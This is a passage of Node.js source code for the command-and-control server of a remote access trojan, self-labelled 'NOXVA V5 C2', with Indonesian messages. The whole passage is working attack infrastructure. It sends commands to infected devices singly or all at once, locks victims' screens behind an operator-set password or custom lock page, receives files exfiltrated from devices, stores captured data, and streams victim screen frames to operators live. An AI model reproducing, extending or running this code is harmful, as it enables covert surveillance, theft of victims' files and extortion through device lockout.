            activeRats.get(deviceId).ws.send(JSON.stringify({ type: 'command', action, extra })); return json(res, 200, { ok: true });
        });
    }
    if (method === 'POST' && pathname === '/api/rat/broadcast') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { action, extra, targetIds } = data; let count = 0;
            for (const [id, rat] of activeRats.entries()) { if (targetIds === 'all' || (Array.isArray(targetIds) && targetIds.includes(id))) { try { rat.ws.send(JSON.stringify({ type: 'command', action, extra })); count++; } catch(e){} } }
            return json(res, 200, { ok: true, sent: count, total: activeRats.size });
        });
    }
    if (method === 'GET' && pathname === '/api/rat/output') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('id'); if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' }); return json(res, 200, activeRats.get(deviceId).lastResult || { error: 'Belum ada hasil' });
    }
    if (method === 'POST' && pathname === '/api/rat/set_lock') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { deviceId, pass } = data; if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' });
            const rat = activeRats.get(deviceId); rat.lockPass = pass; rat.ws.send(JSON.stringify({ type: 'command', action: 'lock_screen', extra: { url: `/lock_screen.html?id=${deviceId}` } })); return json(res, 200, { success: true });
        });
    }
    if (method === 'POST' && pathname === '/api/rat/check_lock') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { deviceId, pass } = data; if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' });
            const rat = activeRats.get(deviceId); if (pass === rat.lockPass) return json(res, 200, { success: true }); return json(res, 200, { success: false, error: 'Sandi salah' });
        });
    }
    if (method === 'POST' && pathname === '/api/rat/chat') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const { deviceId, message } = data; if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' });
            const rat = activeRats.get(deviceId); if (!rat.chats) rat.chats = []; rat.chats.push({ from: 'target', message, time: Date.now() }); return json(res, 200, { ok: true });
        });
    }
    if (method === 'GET' && pathname === '/api/rat/chat') {
        if (authUser && authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('id'); if (!activeRats.has(deviceId)) return json(res, 404, { error: 'Device offline' }); return json(res, 200, activeRats.get(deviceId).chats || []);
    }

    if (method === 'POST' && pathname === '/api/rat/custom_lock') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' });
            const html = data.html || ''; if (!html) return json(res, 400, { error: 'HTML kosong' });
            try { fs.writeFileSync(CUSTOM_LOCK_FILE, html); return json(res, 200, { ok: true, size: html.length }); } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }
    if (method === 'GET' && pathname === '/api/rat/custom_lock') {
        if (!fs.existsSync(CUSTOM_LOCK_FILE)) return json(res, 404, { error: 'Belum ada custom lock' });
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return res.end(fs.readFileSync(CUSTOM_LOCK_FILE, 'utf8'));
    }

    if (method === 'GET' && pathname === '/api/rat/captures') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('deviceId'); const type = url.searchParams.get('type'); const label = url.searchParams.get('label');
        let caps = getCaptures(); if (deviceId) caps = caps.filter(c => c.id === deviceId); if (type) caps = caps.filter(c => c.type === type); if (label) caps = caps.filter(c => c.label === label);
        return json(res, 200, caps.slice(-200));
    }

    if (method === 'POST' && pathname === '/api/rat/file_meta') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' }); if (!activeRats.has(data.id)) return json(res, 403, { error: 'Device tidak dikenal' });
            let caps = getCaptures(); caps.push({ id: data.id, type: 'apk_file_meta', data, time: Date.now() }); if (caps.length > 300) caps = caps.slice(-300); saveCaptures(caps); return json(res, 200, { ok: true });
        });
    }
    if (method === 'POST' && pathname === '/api/rat/file_data') {
        return readBody(req, (err, data) => {
            if (err) return json(res, 400, { error: 'Bad JSON' }); if (!activeRats.has(data.id)) return json(res, 403, { error: 'Device tidak dikenal' });
            const deviceId = String(data.id || 'unknown').replace(/[^a-zA-Z0-9._-]/g, '_'); const safeName = String(data.name || 'file').replace(/[^a-zA-Z0-9._-]/g, '_');
            if (!safeName || !data.base64) return json(res, 400, { error: 'name + base64 required' });
            const dir = path.join(RAT_FILES_DIR, deviceId); try { fs.mkdirSync(dir, { recursive: true }); } catch(_) {}
            const filePath = path.join(dir, safeName);
            try { fs.writeFileSync(filePath, Buffer.from(data.base64, 'base64')); return json(res, 200, { ok: true, name: safeName, size: fs.statSync(filePath).size }); } catch (e) { return json(res, 500, { error: e.message }); }
        });
    }
    if (method === 'GET' && pathname === '/api/rat/file_list') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('deviceId'); if (!deviceId) return json(res, 400, { error: 'deviceId required' });
        const safeDevice = String(deviceId).replace(/[^a-zA-Z0-9._-]/g, '_'); const dir = path.join(RAT_FILES_DIR, safeDevice);
        if (!fs.existsSync(dir)) return json(res, 200, []);
        const list = fs.readdirSync(dir).map(name => { const st = fs.statSync(path.join(dir, name)); return { name, size: st.size, mtime: st.mtimeMs }; }); return json(res, 200, list);
    }
    if (method === 'GET' && pathname === '/api/rat/file_download') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('deviceId'); const name = path.basename(url.searchParams.get('name') || '');
        if (!deviceId || !name) return json(res, 400, { error: 'deviceId & name required' });
        const safeDevice = String(deviceId).replace(/[^a-zA-Z0-9._-]/g, '_'); const filePath = path.join(RAT_FILES_DIR, safeDevice, name);
        if (!filePath.startsWith(RAT_FILES_DIR) || !fs.existsSync(filePath)) return json(res, 404, { error: 'File tidak ditemukan' });
        const st = fs.statSync(filePath); res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': `attachment; filename="${name}"`, 'Content-Length': st.size }); return fs.createReadStream(filePath).pipe(res);
    }
    if (method === 'GET' && pathname === '/api/rat/screen_frame') {
        if (authUser.role !== 'admin') return json(res, 403, { error: 'Hanya admin' });
        const deviceId = url.searchParams.get('deviceId'); if (!deviceId) return json(res, 400, { error: 'deviceId required' });
        const frame = screenFrames.get(deviceId); if (!frame) return json(res, 200, { frame: null, time: 0 }); return json(res, 200, { frame, time: screenFrameTimes.get(deviceId) || 0 });
    }

    if (method === 'GET') return serveStatic(res, pathname);
    res.writeHead(405); res.end('Method Not Allowed');
});

const wss = new WebSocketServer({ server, path: '/rat' });
const adminSubscribers = new Set();
function broadcastToAdmins(data) { const payload = JSON.stringify(data); for (const client of adminSubscribers) { if (client.readyState === 1) { try { client.send(payload); } catch(e){} } } }
wss.on('connection', (ws) => {
    ws.on('message', (msg) => {
        try {
            const data = JSON.parse(msg);
            if (data.type === 'admin') {
                const uname = verifyToken(data.token); if (!uname) { ws.send(JSON.stringify({ type: 'admin_error', message: 'Token invalid' })); return; }
                const users = getUsers(); if (!users[uname] || users[uname].role !== 'admin') { ws.send(JSON.stringify({ type: 'admin_error', message: 'Bukan admin' })); return; }
                adminSubscribers.add(ws); ws.send(JSON.stringify({ type: 'admin_ok', devices: Array.from(activeRats.entries()).map(([id, d]) => ({ id, ...d.info })) }));
            } else if (data.type === 'register') {
                const existing = activeRats.get(data.deviceId); if (existing) { existing.ws = ws; existing.info = data; } else { activeRats.set(data.deviceId, { ws, info: data, chats: [], lastResult: {}, lockPass: '123456' }); }
                broadcastToAdmins({ type: 'device_connect', device: { id: data.deviceId, ...data } });
            } else if (data.type === 'response' && activeRats.has(data.deviceId)) {
                activeRats.get(data.deviceId).lastResult = data; broadcastToAdmins({ type: 'device_response', deviceId: data.deviceId, data });
            } else if (data.type === 'screen_frame' && data.deviceId) {
                screenFrames.set(data.deviceId, data.frame); screenFrameTimes.set(data.deviceId, Date.now()); broadcastToAdmins({ type: 'screen_frame', deviceId: data.deviceId, frame: data.frame, time: Date.now() });
            }
        } catch (e) {}
    });
    ws.on('close', () => {
        adminSubscribers.delete(ws);
        for (const [id, rat] of activeRats.entries()) { if (rat.ws === ws) { activeRats.delete(id); screenFrames.delete(id); screenFrameTimes.delete(id); broadcastToAdmins({ type: 'device_disconnect', deviceId: id }); break; } }
    });
});

const wssChat = new WebSocketServer({ server, path: '/ws' });
const chatClients = new Map();
wssChat.on('connection', (ws) => {
    ws.on('message', (msg) => {
        try {
            const data = JSON.parse(msg);
            if (data.type === 'join') {
                const id = crypto.randomBytes(4).toString('hex'); chatClients.set(ws, { id, name: data.name });
                ws.send(JSON.stringify({ type: 'welcome', id })); ws.send(JSON.stringify({ type: 'history', messages: chatHistory }));
                broadcastChat({ type: 'users', users: Array.from(chatClients.values()).map(u => ({ id: u.id, name: u.name })) });
            } else if (data.type === 'message') {
                const user = chatClients.get(ws); if (!user) return;
                const m = { id: user.id, name: user.name, text: data.text, mediaType: data.mediaType, mediaData: data.mediaData, time: Date.now() };
                chatHistory.push(m); if (chatHistory.length > 100) chatHistory.shift(); fs.writeFileSync(CHAT_HISTORY_FILE, JSON.stringify(chatHistory)); broadcastChat({ type: 'message', ...m });
            }
        } catch (e) {}
    });
    ws.on('close', () => { chatClients.delete(ws); broadcastChat({ type: 'users', users: Array.from(chatClients.values()).map(u => ({ id: u.id, name: u.name })) }); });
});
function broadcastChat(data) { const payload = JSON.stringify(data); for (const c of wssChat.clients) { if (c.readyState === 1) c.send(payload); } }

function json(res, code, obj) { if (typeof code !== 'number') code = 200; res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(obj)); }
function readBody(req, cb) { const chunks = []; req.on('data', c => chunks.push(c)); req.on('end', () => { try { cb(null, JSON.parse(Buffer.concat(chunks).toString('utf8') || '{}')); } catch (e) { cb(e); } }); }
function handleMultipart(req, cb) {
    const chunks = []; req.on('data', c => chunks.push(c));
    req.on('end', () => {
        try {
            const buffer = Buffer.concat(chunks); const bm = (req.headers['content-type'] || '').match(/boundary=(.+)$/); if (!bm) return cb(new Error('No boundary'));
            const parts = buffer.toString('binary').split('--' + bm[1]); const fields = {}, files = {};
            parts.forEach(part => {
                if (part.includes('Content-Disposition')) {
                    const name = (part.match(/name="([^"]+)"/) || [])[1]; const filename = (part.match(/filename="([^"]+)"/) || [])[1];
                    if (name) {
                        if (filename) { const content = part.split('\r\n\r\n')[1].split('\r\n--')[0]; const tmp = path.join(ROOT, 'tmp_' + Date.now() + '_' + filename); fs.writeFileSync(tmp, Buffer.from(content, 'binary')); files[name] = { originalFilename: filename, path: tmp }; }
                        else { fields[name] = part.split('\r\n\r\n')[1].split('\r\n')[0]; }
                    }
                }
            }); cb(null, fields, files);
        } catch (e) { cb(e); }
    });
}

setInterval(() => { const now = Date.now(); for (const [u, ts] of lastSeen.entries()) { if (now - ts > 30 * 60 * 1000) lastSeen.delete(u); } }, 5 * 60 * 1000);
setInterval(() => {
    const users = getUsers(); const now = Date.now(); let changed = false;
    for (const u in users) {
        const user = users[u];
        if (user.dueDate && user.remaining > 0) { if (new Date(user.dueDate).getTime() < now) { delete users[u]; changed = true; } }
    }
    if (changed) saveUsers(users);
}, 60 * 60 * 1000);

setInterval(() => {
    const now = Date.now();
    for (const [id, t] of screenFrameTimes.entries()) { if (now - t > 60000) { screenFrames.delete(id); screenFrameTimes.delete(id); } }
}, 120000);

server.listen(PORT, () => {
    console.log(`[NOXVA V5 C2] Server on http://localhost:${PORT}`);
    setTimeout(() => { resumeAllSenders(); }, 3000);
});
